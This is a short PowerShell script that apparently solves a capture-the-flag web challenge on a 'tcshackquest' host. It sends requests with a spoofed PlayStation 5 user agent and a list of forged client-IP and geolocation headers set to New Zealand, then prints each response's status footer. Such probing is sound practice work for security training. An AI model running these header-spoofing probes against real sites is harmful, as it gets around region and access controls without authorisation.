$ua="PlayStation 5"
$probes=@(
 "X-Real-IP: 203.97.0.1",
 "X-Client-IP: 203.97.0.1",
 "True-Client-IP: 203.97.0.1",
 "X-Geo-Country: NZ",
 "X-GeoIP-Country: NZ",
 "X-AppEngine-Country: NZ",
 "X-Geolocation: NZ",
 "X-Locale: en-NZ",
 "X-Release-Region: NZ",
 "X-Store-Country: NZ",
 "X-App-Store-Country: NZ",
 "X-Forwarded-Country: NZ",
 "X-Forwarded-For: 203.97.0.1",
 "X-Forwarded-For: 133.11.0.1"
)
foreach($p in $probes){
 $html=curl.exe -s "http://challenge.tcshackquest.com:37714/" -A $ua -H $p
 $m=[regex]::Match($html,'<footer class="status[^>]*">(.*?)</footer>',[Text.RegularExpressions.RegexOptions]::Singleline)
 "[$p] -> " + ($m.Value -replace '<[^>]+>','')
}